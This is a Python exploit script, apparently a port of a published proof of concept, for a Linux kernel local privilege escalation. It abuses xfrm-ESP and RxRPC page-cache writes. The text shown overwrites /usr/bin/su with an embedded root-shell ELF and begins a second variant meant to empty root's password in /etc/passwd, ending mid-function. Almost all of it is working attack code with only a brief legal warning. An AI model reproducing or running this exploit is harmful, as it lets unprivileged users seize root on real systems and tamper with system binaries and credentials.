#!/usr/bin/env python3
"""
Dirty Frag — Linux Kernel Universal LPE (xfrm-ESP + RxRPC Page-Cache Write)
Python 3 reimplementation of the official V4bel/dirtyfrag PoC.

Chains two deterministic page-cache write primitives:
  1. xfrm-ESP: authencesn scratch write via splice(MSG_SPLICE_PAGES)
     -> overwrites /usr/bin/su with 192B root-shell ELF
  2. RxRPC/rxkad: pcbc(fcrypt) in-place decrypt via splice
     -> empties root's password field in /etc/passwd (PAM nullok)

WARNING: For authorized security research only.
Running this against systems you do not own is illegal.

Usage: python3 dirty_frag_exp.py [--force-esp] [--force-rxrpc] [-v/--verbose]
"""

import os, sys, struct, socket, select, time, fcntl, mmap, termios, tty, pty, signal
import ctypes, ctypes.util
from struct import pack, unpack

_libc = ctypes.CDLL(ctypes.util.find_library("c"), use_errno=True)

SYS_unshare = 272; SYS_add_key = 248; SYS_keyctl = 249
CLONE_NEWUSER = 0x10000000; CLONE_NEWNET = 0x40000000

def _syscall(nr, *args):
    _libc.syscall.restype = ctypes.c_long
    ca = [ctypes.c_long(a) for a in args]
    _libc.syscall.argtypes = [ctypes.c_long] * (1 + len(ca))
    r = _libc.syscall(ctypes.c_long(nr), *ca)
    if r < 0:
        raise OSError(ctypes.get_errno(), os.strerror(ctypes.get_errno()))
    return r

def sys_unshare(flags):
    return _syscall(SYS_unshare, flags)

def sys_add_key(ktype, desc, payload, ringid):
    _t = ctypes.create_string_buffer(ktype.encode() if isinstance(ktype, str) else ktype)
    _d = ctypes.create_string_buffer(desc.encode() if isinstance(desc, str) else desc)
    _p = (ctypes.c_char * len(payload))(*payload)
    _libc.syscall.restype = ctypes.c_long
    _libc.syscall.argtypes = [ctypes.c_long, ctypes.c_char_p, ctypes.c_char_p,
                               ctypes.c_char_p, ctypes.c_long, ctypes.c_long]
    r = _libc.syscall(ctypes.c_long(SYS_add_key), _t, _d, _p,
                      ctypes.c_long(len(payload)), ctypes.c_long(ringid))
    if r < 0:
        raise OSError(ctypes.get_errno(), os.strerror(ctypes.get_errno()))
    return r

def sys_keyctl(cmd, a2=0, a3=0, a4=0, a5=0):
    return _syscall(SYS_keyctl, cmd, a2, a3, a4, a5)

AF_NETLINK=16; AF_INET=2; AF_RXRPC=33; AF_ALG=38
SOCK_DGRAM=2; SOCK_SEQPACKET=5
SOL_ALG=279; SOL_RXRPC=272; IPPROTO_UDP=17
NETLINK_XFRM=6

UDP_ENCAP=100; UDP_ENCAP_ESPINUDP=2
XFRM_MSG_NEWSA=16; NLM_F_REQUEST=1; NLM_F_ACK=4
IPPROTO_ESP=50; XFRM_MODE_TRANSPORT=0; XFRM_STATE_ESN=0x20
XFRMA_ALG_AUTH_TRUNC=9; XFRMA_ALG_CRYPT=7
XFRMA_ENCAP=10; XFRMA_REPLAY_ESN_VAL=13
ENC_PORT=4500; SEQ_VAL=200; REPLAY_SEQ=100
TARGET_SU="/usr/bin/su"
PATCH_OFFSET=0; PAYLOAD_LEN=192; ENTRY_OFFSET=0x78
KEY_SPEC_PROCESS_KEYRING=-2
ALG_SET_KEY=1; ALG_SET_OP=3; ALG_SET_IV=4
ALG_OP_ENCRYPT=0; ALG_OP_DECRYPT=1
RXRPC_SECURITY_KEY=1; RXRPC_MIN_SECURITY_LEVEL=2; RXRPC_SECURITY_AUTH=1
RXRPC_USER_CALL_ID=1
RXRPC_PACKET_TYPE_DATA=1; RXRPC_PACKET_TYPE_CHALLENGE=6
RXRPC_CLIENT_INITIATED=0x01; RXRPC_LAST_PACKET=0x04
SPLICE_F_MOVE=1; SPLICE_F_NONBLOCK=2

SHELL_ELF = bytes([
    0x7f,0x45,0x4c,0x46,0x02,0x01,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x02,0x00,0x3e,0x00,0x01,0x00,0x00,0x00,0x78,0x00,0x40,0x00,0x00,0x00,0x00,0x00,
    0x40,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x00,0x00,0x00,0x40,0x00,0x38,0x00,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x01,0x00,0x00,0x00,0x05,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x00,0x40,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x40,0x00,0x00,0x00,0x00,0x00,
    0xb8,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0xb8,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x10,0x00,0x00,0x00,0x00,0x00,0x00,0x31,0xff,0x31,0xf6,0x31,0xc0,0xb0,0x6a,
    0x0f,0x05,0xb0,0x69,0x0f,0x05,0xb0,0x74,0x0f,0x05,0x6a,0x00,0x48,0x8d,0x05,0x12,
    0x00,0x00,0x00,0x50,0x48,0x89,0xe2,0x48,0x8d,0x3d,0x12,0x00,0x00,0x00,0x31,0xf6,
    0x6a,0x3b,0x58,0x0f,0x05,0x54,0x45,0x52,0x4d,0x3d,0x78,0x74,0x65,0x72,0x6d,0x00,
    0x2f,0x62,0x69,0x6e,0x2f,0x73,0x68,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
])

SU_MARKER = bytes([0x31, 0xff, 0x31, 0xf6, 0x31, 0xc0, 0xb0, 0x6a])
SESSION_KEY = bytearray([0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08])

VERBOSE = bool(os.getenv("DIRTYFRAG_VERBOSE"))

def LOG(fmt, *a): print("[+] " + fmt % a, file=sys.stderr)
def WARN(fmt, *a): print("[!] " + fmt % a, file=sys.stderr)
def DBG(fmt, *a):
    if VERBOSE: print("[.] " + fmt % a, file=sys.stderr)

# ── fcrypt (kernel crypto/fcrypt.c port) ─────────────────────────────────────

_S0 = bytes([
    0xea,0x7f,0xb2,0x64,0x9d,0xb0,0xd9,0x11,0xcd,0x86,0x86,0x91,0x0a,0xb2,0x93,0x06,
    0x0e,0x06,0xd2,0x65,0x73,0xc5,0x28,0x60,0xf2,0x20,0xb5,0x38,0x7e,0xda,0x9f,0xe3,
    0xd2,0xcf,0xc4,0x3c,0x61,0xff,0x4a,0x4a,0x35,0xac,0xaa,0x5f,0x2b,0xbb,0xbc,0x53,
    0x4e,0x9d,0x78,0xa3,0xdc,0x09,0x32,0x10,0xc6,0x6f,0x66,0xd6,0xab,0xa9,0xaf,0xfd,
    0x3b,0x95,0xe8,0x34,0x9a,0x81,0x72,0x80,0x9c,0xf3,0xec,0xda,0x9f,0x26,0x76,0x15,
    0x3e,0x55,0x4d,0xde,0x84,0xee,0xad,0xc7,0xf1,0x6b,0x3d,0xd3,0x04,0x49,0xaa,0x24,
    0x0b,0x8a,0x83,0xba,0xfa,0x85,0xa0,0xa8,0xb1,0xd4,0x01,0xd8,0x70,0x64,0xf0,0x51,
    0xd2,0xc3,0xa7,0x75,0x8c,0xa5,0x64,0xef,0x10,0x4e,0xb7,0xc6,0x61,0x03,0xeb,0x44,
    0x3d,0xe5,0xb3,0x5b,0xae,0xd5,0xad,0x1d,0xfa,0x5a,0x1e,0x33,0xab,0x93,0xa2,0xb7,
    0xe7,0xa8,0x45,0xa4,0xcd,0x29,0x63,0x44,0xb6,0x69,0x7e,0x2e,0x62,0x03,0xc8,0xe0,
    0x17,0xbb,0xc7,0xf3,0x3f,0x36,0xba,0x71,0x8e,0x97,0x65,0x60,0x69,0xb6,0xf6,0xe6,
    0x6e,0xe0,0x81,0x59,0xe8,0xaf,0xdd,0x95,0x22,0x99,0xfd,0x63,0x19,0x74,0x61,0xb1,
    0xb6,0x5b,0xae,0x54,0xb3,0x70,0xff,0xc6,0x3b,0x3e,0xc1,0xd7,0xe1,0x0e,0x76,0xe5,
    0x36,0x4f,0x59,0xc7,0x08,0x6e,0x82,0xa6,0x93,0xc4,0xaa,0x26,0x49,0xe0,0x21,0x64,
    0x07,0x9f,0x64,0x81,0x9c,0xbf,0xf9,0xd1,0x43,0xf8,0xb6,0xb9,0xf1,0x24,0x75,0x03,
    0xe4,0xb0,0x99,0x46,0x3d,0xf5,0xd1,0x39,0x72,0x12,0xf6,0xba,0x0c,0x0d,0x42,0x2e,
])
_S1 = bytes([
    0x77,0x14,0xa6,0xfe,0xb2,0x5e,0x8c,0x3e,0x67,0x6c,0xa1,0x0d,0xc2,0xa2,0xc1,0x85,
    0x6c,0x7b,0x67,0xc6,0x23,0xe3,0xf2,0x89,0x50,0x9c,0x03,0xb7,0x73,0xe6,0xe1,0x39,
    0x31,0x2c,0x27,0x9f,0xa5,0x69,0x44,0xd6,0x23,0x83,0x98,0x7d,0x3c,0xb4,0x2d,0x99,
    0x1c,0x1f,0x8c,0x20,0x03,0x7c,0x5f,0xad,0xf4,0xfa,0x95,0xca,0x76,0x44,0xcd,0xb6,
    0xb8,0xa1,0xa1,0xbe,0x9e,0x54,0x8f,0x0b,0x16,0x74,0x31,0x8a,0x23,0x17,0x04,0xfa,
    0x79,0x84,0xb1,0xf5,0x13,0xab,0xb5,0x2e,0xaa,0x0c,0x60,0x6b,0x5b,0xc4,0x4b,0xbc,
    0xe2,0xaf,0x45,0x73,0xfa,0xc9,0x49,0xcd,0x00,0x92,0x7d,0x97,0x7a,0x18,0x60,0x3d,
    0xcf,0x5b,0xde,0xc6,0xe2,0xe6,0xbb,0x8b,0x06,0xda,0x08,0x15,0x1b,0x88,0x6a,0x17,
    0x89,0xd0,0xa9,0xc1,0xc9,0x70,0x6b,0xe5,0x43,0xf4,0x68,0xc8,0xd3,0x84,0x28,0x0a,
    0x52,0x66,0xa3,0xca,0xf2,0xe3,0x7f,0x7a,0x31,0xf7,0x88,0x94,0x5e,0x9c,0x63,0xd5,
    0x24,0x66,0xfc,0xb3,0x57,0x25,0xbe,0x89,0x44,0xc4,0xe0,0x8f,0x23,0x3c,0x12,0x52,
    0xf5,0x1e,0xf4,0xcb,0x18,0x33,0x1f,0xf8,0x69,0x10,0x9d,0xd3,0xf7,0x28,0xf8,0x30,
    0x05,0x5e,0x32,0xc0,0xd5,0x19,0xbd,0x45,0x8b,0x5b,0xfd,0xbc,0xe2,0x5c,0xa9,0x96,
    0xef,0x70,0xcf,0xc2,0x2a,0xb3,0x61,0xad,0x80,0x48,0x81,0xb7,0x1d,0x43,0xd9,0xd7,
    0x45,0xf0,0xd8,0x8a,0x59,0x7c,0x57,0xc1,0x79,0xc7,0x34,0xd6,0x43,0xdf,0xe4,0x78,
    0x16,0x06,0xda,0x92,0x76,0x51,0xe1,0xd4,0x70,0x03,0xe0,0x2f,0x96,0x91,0x82,0x80,
])
_S2 = bytes([
    0xf0,0x37,0x24,0x53,0x2a,0x03,0x83,0x86,0xd1,0xec,0x50,0xf0,0x42,0x78,0x2f,0x6d,
    0xbf,0x80,0x87,0x27,0x95,0xe2,0xc5,0x5d,0xf9,0x6f,0xdb,0xb4,0x65,0x6e,0xe7,0x24,
    0xc8,0x1a,0xbb,0x49,0xb5,0x0a,0x7d,0xb9,0xe8,0xdc,0xb7,0xd9,0x45,0x20,0x1b,0xce,
    0x59,0x9d,0x6b,0xbd,0x0e,0x8f,0xa3,0xa9,0xbc,0x74,0xa6,0xf6,0x7f,0x5f,0xb1,0x68,
    0x84,0xbc,0xa9,0xfd,0x55,0x50,0xe9,0xb6,0x13,0x5e,0x07,0xb8,0x95,0x02,0xc0,0xd0,
    0x6a,0x1a,0x85,0xbd,0xb6,0xfd,0xfe,0x17,0x3f,0x09,0xa3,0x8d,0xfb,0xed,0xda,0x1d,
    0x6d,0x1c,0x6c,0x01,0x5a,0xe5,0x71,0x3e,0x8b,0x6b,0xbe,0x29,0xeb,0x12,0x19,0x34,
    0xcd,0xb3,0xbd,0x35,0xea,0x4b,0xd5,0xae,0x2a,0x79,0x5a,0xa5,0x32,0x12,0x7b,0xdc,
    0x2c,0xd0,0x22,0x4b,0xb1,0x85,0x59,0x80,0xc0,0x30,0x9f,0x73,0xd3,0x14,0x48,0x40,
    0x07,0x2d,0x8f,0x80,0x0f,0xce,0x0b,0x5e,0xb7,0x5e,0xac,0x24,0x94,0x4a,0x18,0x15,
    0x05,0xe8,0x02,0x77,0xa9,0xc7,0x40,0x45,0x89,0xd1,0xea,0xde,0x0c,0x79,0x2a,0x99,
    0x6c,0x3e,0x95,0xdd,0x8c,0x7d,0xad,0x6f,0xdc,0xff,0xfd,0x62,0x47,0xb3,0x21,0x8a,
    0xec,0x8e,0x19,0x18,0xb4,0x6e,0x3d,0xfd,0x74,0x54,0x1e,0x04,0x85,0xd8,0xbc,0x1f,
    0x56,0xe7,0x3a,0x56,0x67,0xd6,0xc8,0xa5,0xf3,0x8e,0xde,0xae,0x37,0x49,0xb7,0xfa,
    0xc8,0xf4,0x1f,0xe0,0x2a,0x9b,0x15,0xd1,0x34,0x0e,0xb5,0xe0,0x44,0x78,0x84,0x59,
    0x56,0x68,0x77,0xa5,0x14,0x06,0xf5,0x2f,0x8c,0x8a,0x73,0x80,0x76,0xb4,0x10,0x86,
])
_S3 = bytes([
    0xa9,0x2a,0x48,0x51,0x84,0x7e,0x49,0xe2,0xb5,0xb7,0x42,0x33,0x7d,0x5d,0xa6,0x12,
    0x44,0x48,0x6d,0x28,0xaa,0x20,0x6d,0x57,0xd6,0x6b,0x5d,0x72,0xf0,0x92,0x5a,0x1b,
    0x53,0x80,0x24,0x70,0x9a,0xcc,0xa7,0x66,0xa1,0x01,0xa5,0x41,0x97,0x41,0x31,0x82,
    0xf1,0x14,0xcf,0x53,0x0d,0xa0,0x10,0xcc,0x2a,0x7d,0xd2,0xbf,0x4b,0x1a,0xdb,0x16,
    0x47,0xf6,0x51,0x36,0xed,0xf3,0xb9,0x1a,0xa7,0xdf,0x29,0x43,0x01,0x54,0x70,0xa4,
    0xbf,0xd4,0x0b,0x53,0x44,0x60,0x9e,0x23,0xa1,0x18,0x68,0x4f,0xf0,0x2f,0x82,0xc2,
    0x2a,0x41,0xb2,0x42,0x0c,0xed,0x0c,0x1d,0x13,0x3a,0x3c,0x6e,0x35,0xdc,0x60,0x65,
    0x85,0xe9,0x64,0x02,0x9a,0x3f,0x9f,0x87,0x96,0xdf,0xbe,0xf2,0xcb,0xe5,0x6c,0xd4,
    0x5a,0x83,0xbf,0x92,0x1b,0x94,0x00,0x42,0xcf,0x4b,0x00,0x75,0xba,0x8f,0x76,0x5f,
    0x5d,0x3a,0x4d,0x09,0x12,0x08,0x38,0x95,0x17,0xe4,0x01,0x1d,0x4c,0xa9,0xcc,0x85,
    0x82,0x4c,0x9d,0x2f,0x3b,0x66,0xa1,0x34,0x10,0xcd,0x59,0x89,0xa5,0x31,0xcf,0x05,
    0xc8,0x84,0xfa,0xc7,0xba,0x4e,0x8b,0x1a,0x19,0xf1,0xa1,0x3b,0x18,0x12,0x17,0xb0,
    0x98,0x8d,0x0b,0x23,0xc3,0x3a,0x2d,0x20,0xdf,0x13,0xa0,0xa8,0x4c,0x0d,0x6c,0x2f,
    0x47,0x13,0x13,0x52,0x1f,0x2d,0xf5,0x79,0x3d,0xa2,0x54,0xbd,0x69,0xc8,0x6b,0xf3,
    0x05,0x28,0xf1,0x16,0x46,0x40,0xb0,0x11,0xd3,0xb7,0x95,0x49,0xcf,0xc3,0x1d,0x8f,
    0xd8,0xe1,0x73,0xdb,0xad,0xc8,0xc9,0xa9,0xa1,0xc2,0xc5,0xe3,0xba,0xfc,0x0e,0x25,
])

_sb0i = [0]*256
_sb1i = [0]*256
_sb2i = [0]*256
_sb3i = [0]*256

def _fcrypt_init():
    for i in range(256):
        _sb0i[i] = _htobe32((_S0[i] << 3) & 0xFFFFFFFF)
        _sb1i[i] = _htobe32((((_S1[i] & 0x1f) << 27) | (_S1[i] >> 5)) & 0xFFFFFFFF)
        _sb2i[i] = _htobe32((_S2[i] << 11) & 0xFFFFFFFF)
        _sb3i[i] = _htobe32((_S3[i] << 19) & 0xFFFFFFFF)

def _ror56(k, n):
    return ((k >> n) | ((k & ((1 << n) - 1)) << (56 - n))) & 0xFFFFFFFFFFFFFFFF

def _htobe32(v):
    return ((v & 0xFF) << 24) | (((v >> 8) & 0xFF) << 16) | (((v >> 16) & 0xFF) << 8) | ((v >> 24) & 0xFF)

def _fc_setkey(key):
    k = 0
    for b in key:
        k = ((k << 7) | (b >> 1)) & 0xFFFFFFFFFFFFFFFF
    s = [0]*16
    for i in range(16):
        s[i] = _htobe32(k & 0xFFFFFFFF)
        if i < 15:
            k = _ror56(k, 11)
    return s

def _fc_decrypt(sched, ct):
    L = struct.unpack("<I", ct[:4])[0]
    R = struct.unpack("<I", ct[4:8])[0]
    sb0, sb1, sb2, sb3 = _sb0i, _sb1i, _sb2i, _sb3i
    for si in (0xf,0xe,0xd,0xc,0xb,0xa,0x9,0x8,0x7,0x6,0x5,0x4,0x3,0x2,0x1,0x0):
        if si & 1 == 1:
            x = sched[si] ^ L
            R ^= sb0[x & 0xFF] ^ sb1[(x >> 8) & 0xFF] ^ sb2[(x >> 16) & 0xFF] ^ sb3[(x >> 24) & 0xFF]
        else:
            x = sched[si] ^ R
            L ^= sb0[x & 0xFF] ^ sb1[(x >> 8) & 0xFF] ^ sb2[(x >> 16) & 0xFF] ^ sb3[(x >> 24) & 0xFF]
    return struct.pack("<II", L, R)

def _splitmix64(s):
    s = (s + 0x9E3779B97F4A7C15) & 0xFFFFFFFFFFFFFFFF
    z = s
    z = ((z ^ (z >> 30)) * 0xBF58476D1CE4E5B9) & 0xFFFFFFFFFFFFFFFF
    z = ((z ^ (z >> 27)) * 0x94D049BB133111EB) & 0xFFFFFFFFFFFFFFFF
    return z ^ (z >> 31), s

def _chk_pa(P): return P[0] == 0x3a and P[1] == 0x3a
def _chk_pb(P): return P[0] == 0x30 and P[1] == 0x3a
def _chk_pc(P):
    return (P[0] == 0x30 and P[1] == 0x3a and P[7] == 0x3a and
            all(P[i] not in (0x3a, 0x00, 0x0a) for i in range(2, 7)))

def _find_K(C, max_iters, check, seed_init, label):
    seed = seed_init & 0xFFFFFFFFFFFFFFFF
    t0 = time.monotonic()
    cL = struct.unpack("<I", C[:4])[0]
    cR = struct.unpack("<I", C[4:8])[0]
    sb0, sb1, sb2, sb3 = _sb0i, _sb1i, _sb2i, _sb3i
    htobe = _htobe32
    ror56 = _ror56
    M = 0xFFFFFFFFFFFFFFFF
    M32 = 0xFFFFFFFF
    for it in range(max_iters):
        seed = (seed + 0x9E3779B97F4A7C15) & M
        z = ((seed ^ (seed >> 30)) * 0xBF58476D1CE4E5B9) & M
        z = ((z ^ (z >> 27)) * 0x94D049BB133111EB) & M
        r = z ^ (z >> 31)
        kb = struct.pack("<Q", r)
        k = (((((((kb[0]>>1)<<7|(kb[1]>>1))<<7|(kb[2]>>1))<<7|(kb[3]>>1))<<7|(kb[4]>>1))<<7|(kb[5]>>1))<<7|(kb[6]>>1))<<7|(kb[7]>>1)
        s0 = htobe(k & M32); k = ror56(k, 11)
        s1 = htobe(k & M32); k = ror56(k, 11)
        s2 = htobe(k & M32); k = ror56(k, 11)
        s3 = htobe(k & M32); k = ror56(k, 11)
        s4 = htobe(k & M32); k = ror56(k, 11)
        s5 = htobe(k & M32); k = ror56(k, 11)
        s6 = htobe(k & M32); k = ror56(k, 11)
        s7 = htobe(k & M32); k = ror56(k, 11)
        s8 = htobe(k & M32); k = ror56(k, 11)
        s9 = htobe(k & M32); k = ror56(k, 11)
        sA = htobe(k & M32); k = ror56(k, 11)
        sB = htobe(k & M32); k = ror56(k, 11)
        sC = htobe(k & M32); k = ror56(k, 11)
        sD = htobe(k & M32); k = ror56(k, 11)
        sE = htobe(k & M32); k = ror56(k, 11)
        sF = htobe(k & M32)
        L, R = cL, cR
        x=sF^L; R^=sb0[x&0xFF]^sb1[(x>>8)&0xFF]^sb2[(x>>16)&0xFF]^sb3[(x>>24)&0xFF]
        x=sE^R; L^=sb0[x&0xFF]^sb1[(x>>8)&0xFF]^sb2[(x>>16)&0xFF]^sb3[(x>>24)&0xFF]
        x=sD^L; R^=sb0[x&0xFF]^sb1[(x>>8)&0xFF]^sb2[(x>>16)&0xFF]^sb3[(x>>24)&0xFF]
        x=sC^R; L^=sb0[x&0xFF]^sb1[(x>>8)&0xFF]^sb2[(x>>16)&0xFF]^sb3[(x>>24)&0xFF]
        x=sB^L; R^=sb0[x&0xFF]^sb1[(x>>8)&0xFF]^sb2[(x>>16)&0xFF]^sb3[(x>>24)&0xFF]
        x=sA^R; L^=sb0[x&0xFF]^sb1[(x>>8)&0xFF]^sb2[(x>>16)&0xFF]^sb3[(x>>24)&0xFF]
        x=s9^L; R^=sb0[x&0xFF]^sb1[(x>>8)&0xFF]^sb2[(x>>16)&0xFF]^sb3[(x>>24)&0xFF]
        x=s8^R; L^=sb0[x&0xFF]^sb1[(x>>8)&0xFF]^sb2[(x>>16)&0xFF]^sb3[(x>>24)&0xFF]
        x=s7^L; R^=sb0[x&0xFF]^sb1[(x>>8)&0xFF]^sb2[(x>>16)&0xFF]^sb3[(x>>24)&0xFF]
        x=s6^R; L^=sb0[x&0xFF]^sb1[(x>>8)&0xFF]^sb2[(x>>16)&0xFF]^sb3[(x>>24)&0xFF]
        x=s5^L; R^=sb0[x&0xFF]^sb1[(x>>8)&0xFF]^sb2[(x>>16)&0xFF]^sb3[(x>>24)&0xFF]
        x=s4^R; L^=sb0[x&0xFF]^sb1[(x>>8)&0xFF]^sb2[(x>>16)&0xFF]^sb3[(x>>24)&0xFF]
        x=s3^L; R^=sb0[x&0xFF]^sb1[(x>>8)&0xFF]^sb2[(x>>16)&0xFF]^sb3[(x>>24)&0xFF]
        x=s2^R; L^=sb0[x&0xFF]^sb1[(x>>8)&0xFF]^sb2[(x>>16)&0xFF]^sb3[(x>>24)&0xFF]
        x=s1^L; R^=sb0[x&0xFF]^sb1[(x>>8)&0xFF]^sb2[(x>>16)&0xFF]^sb3[(x>>24)&0xFF]
        x=s0^R; L^=sb0[x&0xFF]^sb1[(x>>8)&0xFF]^sb2[(x>>16)&0xFF]^sb3[(x>>24)&0xFF]
        P = struct.pack("<II", L, R)
        if check(P):
            dt = time.monotonic() - t0
            LOG("%s found after %d iters %.2fs (%.2fM/s) K=%s P=%s", label, it, dt,
                it/dt/1e6, kb.hex(), P.hex())
            return kb, P
        if it > 0 and (it & 0x3ffffff) == 0:
            dt = time.monotonic() - t0
            DBG("[%s %.1fs] iter=%d (%.2fM/s)", label, dt, it, it/dt/1e6)
    return None, None

# ── ESP variant ──────────────────────────────────────────────────────────────

def _ifup_lo():
    s = socket.socket(AF_INET, SOCK_DGRAM, 0)
    import array
    ifr = array.array('B', b'\x00' * 40)
    ifr[:2] = array.array('B', b'lo')
    fcntl.ioctl(s.fileno(), 0x8913, ifr)
    flags = struct.unpack_from('<H', ifr, 16)[0]
    struct.pack_into('<H', ifr, 16, flags | 0x41)
    fcntl.ioctl(s.fileno(), 0x8914, ifr)
    s.close()

def _setup_userns():
    uid, gid = os.getuid(), os.getgid()
    sys_unshare(CLONE_NEWUSER | CLONE_NEWNET)
    with open("/proc/self/setgroups", 'w') as f: f.write("deny")
    with open("/proc/self/uid_map", 'w') as f: f.write(f"0 {uid} 1")
    with open("/proc/self/gid_map", 'w') as f: f.write(f"0 {gid} 1")
    _ifup_lo()

def _nl_attr(buf, off, atype, data):
    dl = len(data)
    rta_len = 4 + dl
    rta_aligned = (rta_len + 3) & ~3
    struct.pack_into('<HH', buf, off, rta_len, atype)
    buf[off+4:off+4+dl] = data
    pad = rta_aligned - 4 - dl
    if pad > 0:
        buf[off+4+dl:off+4+dl+pad] = b'\x00' * pad
    return off + rta_aligned

def _add_xfrm_sa(spi, seqhi):
    sk = socket.socket(AF_NETLINK, socket.SOCK_RAW, NETLINK_XFRM)
    sk.bind((0, 0))
    buf = bytearray(4096)
    lo = struct.unpack("<I", socket.inet_aton("127.0.0.1"))[0]
    xs_sz = 220
    struct.pack_into('<IHHII', buf, 0, 16 + xs_sz, XFRM_MSG_NEWSA,
                     NLM_F_REQUEST | NLM_F_ACK, os.getpid(), 1)
    o = 16
    struct.pack_into('<I', buf, o, lo); o += 16
    struct.pack_into('>I', buf, o, spi); o += 4
    buf[o] = IPPROTO_ESP; o += 3
    struct.pack_into('<I', buf, o, lo); o += 16
    struct.pack_into('<H', buf, o, AF_INET); o += 2
    buf[o] = XFRM_MODE_TRANSPORT; o += 1
    buf[o] = 0; o += 1
    struct.pack_into('<I', buf, o, 0x1234); o += 4
    struct.pack_into('<I', buf, o, XFRM_STATE_ESN); o += 4
    struct.pack_into('<Q', buf, o, 0xFFFFFFFFFFFFFFFF); o += 8
    struct.pack_into('<Q', buf, o, 0xFFFFFFFFFFFFFFFF); o += 8
    struct.pack_into('<Q', buf, o, 0xFFFFFFFFFFFFFFFF); o += 8
    struct.pack_into('<Q', buf, o, 0xFFFFFFFFFFFFFFFF); o += 8
    struct.pack_into('<H', buf, o, AF_INET); o += 2
    buf[o] = 32; o += 1; buf[o] = 32; o += 1; o += 2
    struct.pack_into('<I', buf, o, lo); o += 16
    struct.pack_into('<I', buf, o, lo); o += 16; o += 16

    a = 16 + xs_sz
    aa = bytearray(72 + 32)
    n = b"hmac(sha256)\0"
    aa[:len(n)] = n
    struct.pack_into('<I', aa, 64, 256)
    struct.pack_into('<I', aa, 68, 128)
    for i in range(32): aa[72+i] = 0xAA
    a = _nl_attr(buf, a, XFRMA_ALG_AUTH_TRUNC, bytes(aa))

    ea = bytearray(68 + 16)
    n2 = b"cbc(aes)\0"
    ea[:len(n2)] = n2
    struct.pack_into('<I', ea, 64, 128)
    for i in range(16): ea[68+i] = 0xBB
    a = _nl_attr(buf, a, XFRMA_ALG_CRYPT, bytes(ea))

    enc = bytearray(16)
    struct.pack_into('<H', enc, 0, UDP_ENCAP_ESPINUDP)
    struct.pack_into('>HH', enc, 2, ENC_PORT, ENC_PORT)
    a = _nl_attr(buf, a, XFRMA_ENCAP, bytes(enc))

    esn = bytearray(28)
    struct.pack_into('<IIIIIII', esn, 0, 1, 0, REPLAY_SEQ, 0, seqhi, 32, 0)
    a = _nl_attr(buf, a, XFRMA_REPLAY_ESN_VAL, bytes(esn))

    struct.pack_into('<I', buf, 0, a)
    sk.sendall(bytes(buf[:a]))
    resp = sk.recv(4096)
    sk.close()
    if len(resp) >= 20:
        if struct.unpack_from('<H', resp, 4)[0] == 2:
            if struct.unpack_from('<i', resp, 16)[0] != 0:
                return False
    return True

def _do_write(path, offset, spi):
    sk_r = socket.socket(AF_INET, SOCK_DGRAM, 0)
    sk_r.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sk_r.bind(("127.0.0.1", ENC_PORT))
    sk_r.setsockopt(IPPROTO_UDP, UDP_ENCAP, struct.pack('<I', UDP_ENCAP_ESPINUDP))
    sk_s = socket.socket(AF_INET, SOCK_DGRAM, 0)
    sk_s.connect(("127.0.0.1", ENC_PORT))
    fd = os.open(path, os.O_RDONLY)
    r, w = os.pipe()
    hdr = struct.pack('>II', spi, SEQ_VAL) + b'\xCC' * 16
    os.write(w, hdr)
    os.splice(fd, offset, w, None, 16, SPLICE_F_MOVE)
    try:
        os.splice(r, None, sk_s.fileno(), None, 40, SPLICE_F_MOVE)
    except OSError:
        pass
    time.sleep(0.15)
    os.close(fd); os.close(r); os.close(w); sk_s.close(); sk_r.close()
    return True

def _corrupt_su():
    _setup_userns()
    time.sleep(0.1)
    for i in range(PAYLOAD_LEN // 4):
        spi = 0xDEADBE10 + i
        sq = ((SHELL_ELF[i*4] << 24) | (SHELL_ELF[i*4+1] << 16) |
              (SHELL_ELF[i*4+2] << 8) | SHELL_ELF[i*4+3])
        if not _add_xfrm_sa(spi, sq):
            DBG("add_xfrm_sa #%d failed", i)
            return False
    for i in range(PAYLOAD_LEN // 4):
        if not _do_write(TARGET_SU, PATCH_OFFSET + i * 4, 0xDEADBE10 + i):
            DBG("do_write #%d failed", i)
            return False
    return True

def su_lpe_main():
    pid = os.fork()
    if pid == 0:
        os._exit(0 if _corrupt_su() else 2)
    _, st = os.waitpid(pid, 0)
    if os.WEXITSTATUS(st) != 0:
        return False
    fd = os.open(TARGET_SU, os.O_RDONLY)
    got = os.pread(fd, 2, ENTRY_OFFSET)
    os.close(fd)
    return got == bytes([0x31, 0xFF])

# ── RxRPC variant ────────────────────────────────────────────────────────────

def _do_unshare():
    uid, gid = os.getuid(), os.getgid()
    sys_unshare(CLONE_NEWUSER | CLONE_NEWNET)
    with open("/proc/self/setgroups", 'w') as f: f.write("deny")
    with open("/proc/self/uid_map", 'w') as f: f.write(f"{uid} {uid} 1")
    with open("/proc/self/gid_map", 'w') as f: f.write(f"{gid} {gid} 1")
    _ifup_lo()

def _build_token():
    now = int(time.time())
    cell = b"evil"
    pad = (4 - (len(cell) & 3)) & 3
    p = bytearray()
    p += pack('>II', 0, len(cell))
    p += cell + b'\x00' * pad
    p += pack('>I', 1)
    tl_off = len(p)
    p += pack('>I', 0)
    ts = len(p)
    p += pack('>III', 2, 0, 1)
    p += bytes(SESSION_KEY)
    p += pack('>IIII', now, now + 86400, 1, 8)
    p += b'\xCC' * 8
    struct.pack_into('>I', p, tl_off, len(p) - ts)
    return bytes(p)

def _add_key(desc):
    try:
        return sys_add_key("rxrpc", desc, _build_token(), KEY_SPEC_PROCESS_KEYRING)
    except OSError:
        return -1

def _alg_pcbc_fcrypt(key):
    s = socket.socket(AF_ALG, SOCK_SEQPACKET, 0)
    s.bind(("skcipher", "pcbc(fcrypt)"))
    s.setsockopt(SOL_ALG, ALG_SET_KEY, key)
    return s

def _alg_op(alg_s, op, iv, data):
    op_fd = alg_s.accept()
    op_fd.setsockopt(SOL_ALG, ALG_SET_OP, struct.pack('<I', op))
